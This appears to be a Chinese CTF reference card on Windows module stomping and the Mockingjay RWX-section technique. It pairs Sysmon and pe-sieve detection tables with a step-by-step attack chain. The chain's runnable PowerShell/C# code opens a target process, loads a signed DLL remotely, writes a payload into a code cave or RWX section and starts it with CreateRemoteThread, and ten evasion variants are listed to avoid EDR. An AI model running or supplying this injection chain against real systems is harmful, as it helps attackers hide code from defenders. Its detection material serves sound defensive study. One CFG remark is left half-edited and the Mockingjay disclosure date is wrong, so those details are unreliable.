---
title: "CTF Misc - 模块踩踏与 Mockingjay"
categories: ["misc"]
topics:
  - "模块踩踏与代码洞定位"
  - "Mockingjay 复用签名 DLL 的 RWX 节"
  - "节区属性与 CFG 位图"
  - "MEM_IMAGE 页 hash 与磁盘比对"
  - "LoadLibrary 远程调用与 kernel32 基址"
  - "Sysmon 8 StartModule 字段"
signals:
  - "Sysmon 8 的 StartModule 为签名 DLL 而 StartFunction 为空"
  - "Sysmon 10 的 GrantedAccess 含 0x28"
  - "模块 .text 页 hash 与磁盘同名 DLL 不一致"
  - "签名模块地址范围内出现 PAGE_EXECUTE_READWRITE 页"
  - "pe-sieve 报 REPLACED 或 HIDDEN 模块"
  - "某模块被重复加载且第二次基址来自非常规路径"
  - "进程内代码洞附近出现非编译器生成的入口指令"
load_when: "EDR 对私有可执行内存或 VirtualProtect 敏感、需要把代码放进签名模块地址空间时加载；也用于从 Sysmon 8 的 StartModule 与模块页 hash 不一致反推踩踏"
---

# CTF Misc - 模块踩踏与 Mockingjay

> **适用版本**：Windows 7–Windows 11 24H2 全版本（模块踩踏为设计层面可用）；Mockingjay 依赖环境内存在带 RWX 节的 DLL（Windows 10/11 通用）
> **最后更新**：2026-12-13
> **覆盖**：模块踩踏的五段动作、代码洞计算、Mockingjay 的 RWX 复用、CFG/ACG 交互、页 hash 检测与两个可复制脚本
> **参考**：klezvirus 的 Module Stomping 系列、Security Joes 的 Mockingjay 研究、Microsoft CFG 文档、hasherezade/pe-sieve

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

模块踩踏的核心不是「注入」，而是**归属欺骗**：让一段执行代码在 VAD 与 `GetMappedFileName` 眼里属于一个合法的签名模块。Triage 时先问「这段地址归谁」，再问「它的内容对不对」。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| Sysmon 8 的 `StartModule` 是合法签名 DLL，`StartFunction` 为空或偏移不像导出函数 | 线程起始地址落在模块的代码洞/节区余量里 | 取 `StartAddress` 算相对 `StartModule` 基址的 RVA，再用 `dumpbin /headers` 对节区范围 |
| 同一 DLL 的 `.text` 在内存中与磁盘文件 hash 不同（pe-sieve `REPLACED`） | 模块节区被改写（踩踏主特征） | `pe-sieve /pid <pid> /shellc 1 /dmode 3` dump 出页内容比对 |
| 签名模块地址范围内出现 `PAGE_EXECUTE_READWRITE` | 要么是 Mockingjay 的宿主节，要么改保护后忘了还原 | `VMMap` 看保护与类型；`!vprot <addr>` 内核视角复核 |
| Sysmon 10 的 `GrantedAccess` 含 `0x28`（`VM_OPERATION|VM_WRITE`） | 有进程在写另一个进程的地址空间 | 追 `SourceImage` 是否是脚本宿主/办公软件 |
| 进程模块列表里某 DLL 的加载路径在 `%TEMP%`/`%APPDATA%` 且 `Signed: false` | 踩踏用的宿主模块本身可疑 | Sysmon 7 的 `Signed`/`Signature` + `sigcheck -a -h` 交叉 |
| 模块被重复加载，第二次的 `BaseAddress` 与第一次不同 | 远程 `LoadLibrary` 为主线程踩踏做准备 | 对比两次 Sysmon 7 的 `ImageLoaded` 与 `UtcTime` |
| 线程数很少（1–2 个）却出现大量模块页被改 | 复用既有线程，没有新线程 | `Get-Process | Select Threads` + `!threads` |
| 代码洞里出现 `push`/`call` 紧随一堆 `int3` 或 0 填充 | 典型的手写位置无关代码 | dump 该 RVA 前后 64 字节做熵与指令规整性判断 |
| `VirtualProtectEx` 遥测显示某模块页从 `R-X` → `RWX` → `R-X` | 经典踩踏的三段保护变化 | 记录目标 RVA；Mockingjay 不会有这段（它不改保护） |
| 模块的节区头里 `Characteristics` 同时含 `0x20000000` 与 `0x80000000` | Mockingjay 的候选宿主（自带 RWX 节） | 离线扫 `msys-2.0.dll`、`libcef.dll` 一类大模块 |

判别上有一条极省事的顺序：**先看 Sysmon 8 的 `StartModule`**。若它是 `kernel32.dll`/`ntdll.dll` 之外的正常 DLL，而 `StartFunction` 为空，基本可以认定起始地址不在导出函数上——这已经排除了「正常远程线程」的大半。

## 核心知识点

### 模块踩踏的五段动作

1. `OpenProcess(PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_CREATE_THREAD)` 打开目标。
2. 目标进程里加载一个**合法签名**模块：已有模块可直接用；没有就远程 `LoadLibraryW`（`CreateRemoteThread` 起在 `kernel32!LoadLibraryW`，返回后 `WaitForSingleObject` 等 DLL 初始化完）。
3. 在该模块里找可写空间：`.text` 的节区余量、代码洞、或自带 RWX 节。
4. 写入 payload（`WriteProcessMemory`）；若目标是 `PAGE_EXECUTE_READ`，先 `VirtualProtectEx(PAGE_EXECUTE_READWRITE)`，写完再还原成 `PAGE_EXECUTE_READ`。
5. 执行：`CreateRemoteThread` 指向写入点，或劫持一个已在跑且起始地址属于该模块的线程（`SuspendThread` → `GetThreadContext` → 改 `Rip` → `SetThreadContext` → `ResumeThread`）。

为什么「归属」有效：Windows 对一个地址的「归属」判定来自 VAD（虚拟地址描述符）与节区对象，不来自 PTE 内容。往 image section 的页里写会触发 copy-on-write，物理页变成私有，**VAD 仍然是 image**，`NtQueryVirtualMemory(MemoryBasicInformation)` 返回 `Type = MEM_IMAGE`、`AllocationBase` 指向模块、`GetMappedFileName` 仍返回 DLL 路径。于是「私有可执行内存」「未归属可执行页」这类基于 `Type`/`AllocationBase` 的规则全部失效。

版本窗口：模块踩踏自 2010 年代即有公开描述，**Windows 10/11 全版本可用**，微软不以 CVE 修补（这是加载器的设计属性）。当前状态：**条件可用**，阻力来自页 hash 比对、`VirtualProtectEx` 遥测与 Sysmon 8 的模块解析，而不是系统补丁。

### 代码洞与节区余量：从 PE 头算出的可写空间

三种可写空间，优先级从高到低：

- **节区余量（slack）**：`SizeOfRawData > VirtualSize` 时，节区尾部有 `SizeOfRawData - VirtualSize` 字节在文件里存在但不在节区的有效数据内，映射后通常仍可写（取决于节属性）。注意 `.text` 的 slack 在节区尾、下一节区头之前。
- **节间空洞**：若 `VirtualAddress` 有重叠或不为 `SectionAlignment` 对齐（非标准链接器产物），节区之间会留可写间隙；签名 DLL 较少见。
- **未初始化节**：`.data`/`.bss` 的 `SizeOfRawData = 0`、`VirtualSize > 0`，整段是运行时补零的可写区，最适合当「代码洞」。

计算方式（`VirtualAddress` 是 RVA，`PointerToRawData` 是文件偏移，两者不要混）：

```text
cave_rva   = section.VirtualAddress + section.Misc_VirtualSize
cave_size  = section.SizeOfRawData - section.Misc_VirtualSize   # >0 才有 slack
file_off   = section.PointerToRawData + section.Misc_VirtualSize
```

工程约束：写入点必须是**指令边界**且此前没有别的函数在跑；`SizeOfImage` 之外的地址不要碰（`NtAllocateVirtualMemory` 会以 `0xC000001D` 拒绝）。另外 `.text` 的 slack 常被 CFG 位图按页覆盖，落点要避开被 CFG 校验的页内偏移（见下节）。

### Mockingjay：不申请、不改权限，直接用模块自带的 RWX 节

2024 年 1 月 Security Joes 公开的思路：不必自己造 RWX，环境里本来就有大量签名 DLL 的某个节同时具备 `IMAGE_SCN_MEM_EXECUTE` 与 `IMAGE_SCN_MEM_WRITE`（常见于需要运行时生成代码/JIT 的运行时，如 Git for Windows 的 `msys-2.0.dll`、部分 Chromium 系 `libcef.dll`）。

流程只有三步：找一个已加载且带 RWX 节的模块 → `WriteProcessMemory` 把 shellcode 写进该节 → `CreateRemoteThread`/线程劫持从该地址执行。**没有 `VirtualAllocEx`、没有 `VirtualProtectEx`**，因此：

- 「分配了 RWX 私有内存」的告警没有素材；
- 「改保护」的遥测没有素材；
- 执行地址的 VAD 归属是一个签名模块。

它与经典踩踏的差别正是「谁提供了可执行空间」：踩踏是**改造已有 RX 页**（必须改保护），Mockingjay 是**借用本就 RWX 的页**（不改保护）。代价是宿主依赖：目标环境必须恰好加载了这类 DLL，而且该节的偏移要足够大以容纳 payload。

版本窗口：Windows 10/11 通用；公开材料把微软的立场归为「DLL 自身设计选择，非安全漏洞」，因此**不会有补丁**。当前状态：**条件可用（环境依赖）**；阻力是 EDR 开始枚举「模块内的 RWX 节」并对其写入做规则。

### CFG、ACG 与节区属性的边界

- **CFG（Control Flow Guard）**：位图在模块加载时按「取过地址的函数」建立。踩踏写入的 shellcode 自身不经过编译器插桩，其内部调用不受检查；但**从被插桩的模块代码间接调用进 payload 页**时，`_guard_dispatch_icall` 会查位图，不在位图内直接 fast fail `0xC0000409`。缓解：`SetProcessValidCallTargets` 把该页登记为有效目标（需要目标进程有 `PROCESS_SET_INFORMATION`? 实为同进程调用或通过注入代码调用），或让落点落在位图已标有效的偏移上（实战很难凑）。
- **ACG（Arbitrary Code Guard，`ProcessMitigationDynamicCodePolicy`）**：禁止新增可执行页、禁止把非可执行页改为可执行，返回 `STATUS_DYNAMIC_CODE_BLOCKED (0xC0000606)`。经典踩踏的 `VirtualProtectEx(RWX)` 会被拦；Mockingjay 因不改变保护，是否被拦取决于该 RWX 页是否被内核视为动态代码页——必须实测，不能想当然。自查：`Get-ProcessMitigation -Id <pid>` 看 `DynamicCode` 是否为 `ON`。
- **节区属性**：`IMAGE_SCN_MEM_EXECUTE (0x20000000)` + `IMAGE_SCN_MEM_WRITE (0x80000000)` 同时置位就是「RWX 节」。加载器不拒绝这种节，但 WDAC/HVCI 不管用户态，所以这块没有系统级兜底。

### 线程启动路径：三种执行入口的遥测差异

| 执行方式 | 触发遥测 | 起始地址解析 | 备注 |
| --- | --- | --- | --- |
| `CreateRemoteThread` | Sysmon 8、ETW-TI 远程线程事件 | Sysmon 填 `StartModule`/`StartFunction` | 最响，但模块归属让它看起来很「合法」 |
| 线程劫持（`SetThreadContext`） | ETW-TI `SETCONTEXT_THREAD_REMOTE`、Sysmon 10 | 无新线程，只有既有线程 `Rip` 变化 | 需要目标进程有可挂起线程 |
| 入口点覆盖 | Sysmon 7 之后无可疑线程 | 调用方是加载器 | 需写宿主 DLL 的 `AddressOfEntryPoint`，常在加载前改文件 |

`CreateRemoteThread` 远程调 `LoadLibraryW` 之所以可行，是因为 `kernel32.dll` 属于 KnownDLLs，**同一会话同一架构下所有进程基址一致**，本进程 `GetProcAddress(GetModuleHandle("kernel32"), "LoadLibraryW")` 得到的地址在目标进程里同样有效。跨会话（服务 vs 用户会话）或跨架构（WOW64）就不再成立，这是踩踏链最常见的翻车点。

### 检测分工：页 hash、节区属性、LoadImage 回调

- **页 hash**：把内存页与磁盘文件的同名 RVA 页做 hash 比对，是唯一能抓「VAD 合法但内容被换」的用户态手段（pe-sieve/Moneta 的做法）。局限是只对比「文件里存在的页」，代码洞里的写入若落在 slack（文件里也有对应字节）也能比出来，落在零填充区则需要基线。
- **节区属性**：枚举模块的 `IMAGE_SECTION_HEADER` 与实际页保护，找 RWX 或「RX 页但 PTE 私有」。后者要靠 `NtQueryVirtualMemory` 的 `MemoryWorkingSetExInformation` 或内核驱动。
- **LoadImage 回调**：`PsSetLoadImageNotifyRoutine` 在映像映射时触发，手动 map 的 image section 也会触发（不依赖 `LoadLibrary`），所以「绕开 LoadLibrary 就没有 Sysmon 7」是错的——Sysmon 7 依然会记录，只是路径可能是 `\Device\HarddiskVolumeX\...` 形态。
- **线程起始地址归属**：Sysmon 8 的 `StartModule` 是最廉价的一手；EDR 更常用的是把 `StartAddress` 与模块导出表、`.pdata` 函数表比对，落在两者之外即标可疑。

## 攻击链与解题流程

### Step 1 选定目标进程与宿主模块

**目的**：找到「有权限、有线程、且已加载大模块」的进程，减少后续远程加载动作（越少动作越少遥测）。

**命令**：

```powershell
# 64 位 PowerShell 才能看 64 位进程的模块；32 位宿主进程要换 32 位 PowerShell
$t = Get-Process -Name explorer -ErrorAction SilentlyContinue | Select-Object -First 1
$t | Select-Object Id, ProcessName, @{n='Threads';e={$_.Threads.Count}}
$t.Modules | Sort-Object ModuleMemorySize -Descending |
    Select-Object -First 15 ModuleName, FileName, ModuleMemorySize, BaseAddress |
    Format-Table -AutoSize
```

**失败分支**：`$t.Modules` 抛 `Access is denied` 说明当前令牌对该进程没有 `PROCESS_QUERY_INFORMATION|PROCESS_VM_READ`，换同完整性或自己启动的进程；`$t` 为 `$null` 说明 explorer 不在当前会话（远程桌面/服务会话），改用 `notepad`/`RuntimeBroker` 一类稳定宿主。

### Step 2 在目标中准备宿主模块

**目的**：确保目标进程里有一个可写又有足够空间的签名模块；已有就直接用，没有就远程 `LoadLibraryW`。

**命令**：

```powershell
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class Stomp {
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool inh, int pid);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr p, IntPtr addr, IntPtr sz, uint t, uint prot);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr p, IntPtr addr, byte[] buf, IntPtr n, out IntPtr w);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr p, IntPtr sa, IntPtr stack, IntPtr start, IntPtr arg, uint flags, out IntPtr tid);
    [DllImport("kernel32.dll", CharSet=CharSet.Unicode)] public static extern IntPtr GetModuleHandleW(string n);
    [DllImport("kernel32.dll", CharSet=CharSet.Ansi)] public static extern IntPtr GetProcAddress(IntPtr m, string n);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
}
'@
# MEM_COMMIT|MEM_RESERVE=0x3000, PAGE_READWRITE=0x04, INFINITE=0xFFFFFFFF
$dllPath = "C:\Program Files\Git\usr\bin\msys-2.0.dll"   # 举例：自带 RWX 节的模块
$h = [Stomp]::OpenProcess(0x1F0FFF, $false, $t.Id)
$pRemote = [Stomp]::VirtualAllocEx($h, [IntPtr]::Zero, [IntPtr]($dllPath.Length*2+2), 0x3000, 0x04)
$bytes = [Text.Encoding]::Unicode.GetBytes($dllPath + [char]0)
$w = [IntPtr]::Zero
[Stomp]::WriteProcessMemory($h, $pRemote, $bytes, [IntPtr]$bytes.Length, [ref]$w)
$loadLib = [Stomp]::GetProcAddress([Stomp]::GetModuleHandleW("kernel32.dll"), "LoadLibraryW")
$tid = [IntPtr]::Zero
$th = [Stomp]::CreateRemoteThread($h, [IntPtr]::Zero, [IntPtr]::Zero, $loadLib, $pRemote, 0, [ref]$tid)
[Stomp]::WaitForSingleObject($th, 0xFFFFFFFF) | Out-Null   # 必须等 DllMain 跑完再写
```

**失败分支**：`CreateRemoteThread` 返回 0 且 `GetLastError()` 为 `5`，说明目标完整性更高或被 PPL 保护（`lsass`/`MsMpEng` 一类），换同级进程；远程 `LoadLibraryW` 卡在 `WaitForSingleObject` 超时，说明目标进程的加载器锁被占（正在初始化别的 DLL），改等 2 秒重试或直接选已加载该模块的进程。

### Step 3 计算可写落点（代码洞/节区余量）

**目的**：拿到「模块基址 + 可写偏移」，并确认这段内存在目标进程里确实可写、且不覆盖任何正在执行的函数。

**命令**：

```powershell
# 用 pefile 算 slack（VirtualSize 与 SizeOfRawData 的差），输出模块内可用偏移
python -c "import pefile,sys; pe=pefile.PE(sys.argv[1]); [print(s.Name.rstrip(bytes([0])).decode(), hex(s.VirtualAddress+s.Misc_VirtualSize), s.SizeOfRawData-s.Misc_VirtualSize) for s in pe.sections if s.SizeOfRawData>s.Misc_VirtualSize]" "C:\Program Files\Git\usr\bin\msys-2.0.dll"
# 交叉验证节属性：Executable 且 Writable 的节就是 Mockingjay 候选
python -c "import pefile,sys; pe=pefile.PE(sys.argv[1]); [print(s.Name.rstrip(bytes([0])).decode(), hex(s.Characteristics)) for s in pe.sections if (s.Characteristics & 0x20000000) and (s.Characteristics & 0x80000000)]" "C:\Program Files\Git\usr\bin\msys-2.0.dll"
```

**失败分支**：`pefile` 报 `PEFormatError` 说明文件不是完整 PE（可能是 catalog 转发的存根），换一个模块；某节 slack 为 0 或小于 payload，改用 `.data` 的整段零区，或直接换带 RWX 节的模块（Mockingjay 路线，Step 4 免改保护）。

### Step 4 写入并在必要时调整页保护

**目的**：把 payload 落到选定偏移；`RX` 页必须临时改成 `RWX` 才能写，写回 `RX` 以降低「RWX 页」特征。

**命令**：

```powershell
Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
public static class Stomp2 {
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualProtectEx(IntPtr p, IntPtr addr, IntPtr sz, uint np, out uint old);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr p, IntPtr addr, byte[] buf, IntPtr n, out IntPtr w);
    [DllImport("kernel32.dll", SetLastError=true)] public static extern bool FlushInstructionCache(IntPtr p, IntPtr addr, IntPtr sz);
}
'@
$target = [IntPtr]($moduleBase.ToInt64() + $caveRva)   # 由 Step 3 得出
$old = 0; $w = [IntPtr]::Zero
# PAGE_EXECUTE_READWRITE=0x40 -> 写入 -> PAGE_EXECUTE_READ=0x20
[Stomp2]::VirtualProtectEx($h, $target, [IntPtr]$payload.Length, 0x40, [ref]$old) | Out-Null
[Stomp2]::WriteProcessMemory($h, $target, $payload, [IntPtr]$payload.Length, [ref]$w) | Out-Null
[Stomp2]::VirtualProtectEx($h, $target, [IntPtr]$payload.Length, 0x20, [ref]$old) | Out-Null
[Stomp2]::FlushInstructionCache($h, $target, [IntPtr]$payload.Length) | Out-Null
```

**失败分支**：`VirtualProtectEx` 返回 `False` 且 `GetLastError()=487`（`ERROR_INVALID_ADDRESS`）说明偏移算到了未提交页，回 Step 3 用 `VirtualSize` 而不是 `SizeOfRawData` 定位；返回 `False` 且错误 `5` 说明目标进程有 ACG（`STATUS_DYNAMIC_CODE_BLOCKED` 会以异常形式出现在目标侧），改 Mockingjay 的既有 RWX 页路线，或放弃该目标。

### Step 5 执行并做归属/内容双验证

**目的**：让代码跑起来，同时确认「内存归属合法」与「页内容异常」这两件事是否如预期——前者是技术目标，后者是检测面。

**命令**：

```powershell
$tid = [IntPtr]::Zero
$th2 = [Stomp]::CreateRemoteThread($h, [IntPtr]::Zero, [IntPtr]::Zero, $target, [IntPtr]::Zero, 0, [ref]$tid)
Start-Sleep -Milliseconds 300
Get-Process -Id $t.Id | Select-Object Id, @{n='Threads';e={$_.Threads.Count}}
# Sysmon 8：看 StartModule / StartFunction 是否被解析成该模块
Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=8} -MaxEvents 10 |
    Select-Object -ExpandProperty Message | Select-String 'StartModule|StartFunction|StartAddress'
# 页 hash 复核（用户态唯一的「内容」判据）
& "$env:TOOLS\pe-sieve64.exe" /pid $t.Id /shellc 1 /dmode 3
```

**失败分支**：目标进程崩溃且事件里是 `0xC0000005`，说明落点不是指令边界或覆盖了在跑的函数，回 Step 3 换节区；崩溃码为 `0xC0000409` 且目标开了 CFG，说明间接调用校验失败，改用 `SetProcessValidCallTargets` 登记或改入口点覆盖路线；`pe-sieve` 什么都没报但 Sysmon 8 已响，说明本地只有内核遥测没有内存扫描，说明踩踏本身成立。

## 常见变体与绕过

1. **经典踩踏（LoadLibrary + `.text` 余量 + `CreateRemoteThread`）** → 条件：目标进程可远程加载 → 差异：最标准，Sysmon 8 会解析出模块名，靠 `StartFunction` 为空暴露。
2. **公开导出函数覆盖** → 条件：模块有导出且调用方不校验 → 差异：把某导出前 16 字节改成 `jmp`，调用方直接触发，无新线程；代价是破坏该导出（容易崩）。
3. **入口点覆盖（DLL 加载前改文件）** → 条件：宿主从可写目录加载该 DLL → 差异：`LoadLibrary` 时 `DllMain` 就跑 payload，与侧加载天然合流；Sysmon 7 只看到一次正常加载。
4. **代码洞 + 线程劫持** → 条件：目标有可挂起的线程 → 差异：不产生新线程，只有 `SETCONTEXT_THREAD_REMOTE`；需要精确保存/恢复上下文，否则目标进程卡死。
5. **模块重载（Module Overloading）** → 条件：能用 `NtCreateSection(SEC_IMAGE)` 从 `\KnownDlls\` 或大文件映射 → 差异：不调 `LoadLibrary`，但 `PsSetLoadImageNotifyRoutine` 仍会记录映射；映像内容可完全由攻击者控制。
6. **Mockingjay（复用 RWX 节）** → 条件：环境里有带 RWX 节的签名 DLL → 差异：零 `VirtualProtect`、零分配，唯一的破绽是「往可执行页写」这一动作本身。
7. **入口点替换 + 反调试延迟** → 条件：需要躲开启动时的扫描窗口 → 差异：`DllMain` 里先 sleep 再写，牺牲时效换扫描窗口。
8. **`SetProcessValidCallTargets` 注册 payload 页** → 条件：目标启用 CFG 且落点固定 → 差异：把 shellcode 页登记为合法间接调用目标，解决 `0xC0000409`，但会改变 CFG 位图（有专门遥测的 EDR 能看到）。
9. **WoW64 踩踏（32 位模块）** → 条件：目标是 32 位进程、攻击者用 64 位工具 → 差异：`SysWOW64` 模块基址与 64 位不同，必须用 32 位注入器或 `Wow64` 相关 API，否则 `ERROR_BAD_EXE_FORMAT (193)`。
10. **踩踏 + 回调投递** → 条件：不想要 `CreateRemoteThread` 的远程线程事件 → 差异：把落点当地址传给 `EnumWindows`/`TpAllocWork` 一类回调，执行线程变成线程池 worker，Sysmon 8 不响。

## 工具与脚本模板

| 工具 | 用途 | 关键参数/版本 |
| --- | --- | --- |
| System Informer | 看模块基址、节区、页保护 | 进程属性 → `Modules`/`Memory`，勾选 `Show type` |
| pe-sieve | 检测 `REPLACED`/`PATCHED`/`HIDDEN` 模块 | `/pid <pid> /shellc 1 /dmode 3`，v0.3.9+ 才稳定报模块替换 |
| Moneta | 专查私有可执行内存与模块异常 | `moneta --mode scan --pid <pid>` |
| HollowsHunter | 全机批量找踩踏与注入 | `-r -n 4 --modules --shellcode` |
| VMMap | 区分 `Image`/`Mapped`/`Private` | 打开 `Show allocation type`，看目标模块段 |
| Process Monitor | 抓 `Load Image` 与写文件 | 过滤器 `Operation is Load Image`、`Path contains .dll` |
| Sysmon | 事件 7/8/10 | v13+，`StartModule`/`StartFunction` 在 8 号事件里 |
| x64dbg | 手工验证落点与上下文 | `Follow in Dump` + `Hardware breakpoint` 看线程 `Rip` |
| WinDbg | 内核视角看 VAD 与保护 | `!address <addr>`、`!vprot <addr>`、`lm a <base>` |
| PE-bear | 看节表与 slack | `Section Headers` 视图，`Raw size` vs `Virtual size` |
| dumpbin | 命令行的节表/导出 | `dumpbin /headers <dll>`、`dumpbin /exports <dll>` |
| Python pefile | 批量算 slack 与 RWX | 见下方脚本 |
| YARA | 静态匹配踩踏产物 | 规则里用 `pe.sections[i].characteristics & 0x80000000` |

可复制的候选宿主扫描脚本（只读文件，不接触运行中进程）：

```python
# rwx_hunter.py —— 找出「自带可写+可执行节」的 DLL（Mockingjay 候选宿主）
# 用法: python rwx_hunter.py "C:\Program Files\Git"
# 输入: 目录；输出: 每个候选 DLL 的路径、节名、RVA、虚拟大小
import os
import sys
import pefile

IMAGE_SCN_MEM_EXECUTE = 0x20000000
IMAGE_SCN_MEM_WRITE = 0x80000000

def scan(root):
    hits = 0
    for dirpath, _, files in os.walk(root):
        for fn in files:
            if not fn.lower().endswith((".dll", ".exe")):
                continue
            path = os.path.join(dirpath, fn)
            try:
                pe = pefile.PE(path, fast_load=True)
            except pefile.PEFormatError:
                continue
            for sec in pe.sections:
                ch = sec.Characteristics
                if ch & IMAGE_SCN_MEM_EXECUTE and ch & IMAGE_SCN_MEM_WRITE:
                    name = sec.Name.rstrip(b"\x00").decode(errors="replace")
                    print(f"{path}\t{name}\tRVA=0x{sec.VirtualAddress:x}"
                          f"\tVSize=0x{sec.Misc_VirtualSize:x}")
                    hits += 1
            pe.close()
    print(f"# hits={hits}", file=sys.stderr)

if __name__ == "__main__":
    scan(sys.argv[1] if len(sys.argv) > 1 else r"C:\Program Files")
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 以为「不进模块就不触发 Sysmon 7」 | 手动映射 image section 后事件照样出现 | 在目标里 `NtMapViewOfSection(SEC_IMAGE)` 后查 Sysmon 7，看 `ImageLoaded` 是否带 `\Device\HarddiskVolume` 前缀 |
| 远程 `LoadLibraryW` 用在别会话/别架构进程 | `CreateRemoteThread` 成功但目标无新模块，或进程崩溃 | 对比两边 `[IntPtr]::Size` 与 `SessionId`；`Get-Process -Id <pid> | Select SessionId` |
| RVA 当文件偏移用 | 写入落在错误页，目标崩溃 `0xC0000005` | `dumpbin /headers` 同时看 `VirtualAddress` 与 `PointerToRawData`，二者不等 |
| 忘了等 `DllMain` 完成就写模块 | 写入被随后加载器初始化覆盖，或写坏重定位页 | `WaitForSingleObject(hThread, INFINITE)` 后再写；Process Monitor 看 `Load Image` 是否早于写 |
| 改回 `PAGE_EXECUTE_READ` 后仍被报 RWX | 改保护只覆盖了一页，payload 跨页 | `VMMap` 看整段范围；`VirtualProtectEx` 的 size 用 `payload.Length` 且向上取整到页 |
| 把 `.text` slack 当成「一定可写」 | 写失败 `0xC0000005`/`0xC000001D` | `!vprot <addr>` 看实际保护；不可写就改保护（会多一条遥测） |
| 目标开了 CFG 仍从 payload 间接调用模块函数 | 目标 fast fail `0xC0000409` | `Get-ProcessMitigation -Id <pid>` 看 `CFG` 状态；用 `SetProcessValidCallTargets` 或避免间接调用 |
| 64 位注入器踩 32 位模块 | `ERROR_BAD_EXE_FORMAT (193)` 或偏移错位 | `(Get-Process -Id <pid>).Modules[0].FileName` 看是否在 `SysWOW64` |

## 进阶方向

1. **CFG 位图与 `SetProcessValidCallTargets`**：读 Microsoft 的 Control Flow Guard 文档与 `LdrpValidateUserCallTarget` 的实现说明，搞清「位图按页 + 位偏移」的粒度，才能在踩踏时选到合法落点。
2. **模块页 hash 的对抗**：研究 pe-sieve 的 `dmode`（dump mode）与 Moneta 的扫描策略，理解「哪些页无法与磁盘比对」（零填充页、重定位页、页尾 slack）。
3. **ETW-TI 的写内存事件**：`Microsoft-Windows-Threat-Intelligence` 的 `KERNEL_THREATINT_TASK_WRITEVM_REMOTE` 与 `PROTECTVM_REMOTE` 字段，判断 EDR 在「保护变更」与「写入」两步里更依赖哪一步。
4. **RWX 节的来源**：为什么现代运行时（msys、libcef、部分 JIT 引擎）需要 RWX 节，以及厂商逐步改为 `W^X` 的迁移现状——这直接决定 Mockingjay 的可用面。

## 参考来源

- [klezvirus — Module Stomping 系列（踩踏与代码洞）](https://klezvirus.github.io/RedTeaming/Evasion/Module_Stomping/) （访问于 2026-12-13）
- [Security Joes — Process Mockingjay: Echoing RWX In Userland](https://www.securityjoes.com/post/process-mockingjay-echoing-rwx-in-userland-to-achieve-code-execution) （访问于 2026-12-13）
- [Microsoft Learn — Control Flow Guard](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard) （访问于 2026-12-13）
- [Microsoft Learn — SetProcessValidCallTargets](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-setprocessvalidcalltargets) （访问于 2026-12-13）
- [Microsoft Learn — Process Mitigation Policies（ACG/Dynamic Code）](https://learn.microsoft.com/en-us/windows/win32/procthread/process-mitigation-policies) （访问于 2026-12-13）
- [hasherezade/pe-sieve — 模块替换与页 hash 检测](https://github.com/hasherezade/pe-sieve) （访问于 2026-12-13）
- [forrest-orr/moneta — 私有可执行内存扫描](https://github.com/forrest-orr/moneta) （访问于 2026-12-13）
- [winsiderss/phnt — 未文档化 NT API 声明](https://github.com/winsiderss/phnt) （访问于 2026-12-13）
